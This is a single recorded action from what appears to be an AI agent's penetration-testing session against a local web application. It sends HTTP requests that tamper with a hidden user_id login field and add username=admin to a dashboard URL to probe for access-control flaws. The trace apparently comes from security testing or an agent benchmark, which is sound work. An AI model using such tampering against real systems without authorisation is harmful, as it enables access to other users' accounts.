# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"userid_tamper_1","params":{"form":{"password":"test","user_id":"1","username":"test"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test"},"reason":"篡改隐藏 user_id=1 登录,看是否越权到其他用户","tool_name":"do_http_request"},{"identifier":"userid_tamper_10000","params":{"form":{"password":"test","user_id":"10000","username":"test"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test"},"reason":"对照:user_id=10000 是否被接受","tool_name":"do_http_request"},{"identifier":"dashboard_username_param","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/dashboard?username=admin"},"reason":"测试 dashboard 的 username 参数是否影响返回内容","tool_name":"do_http_request"}]}
```

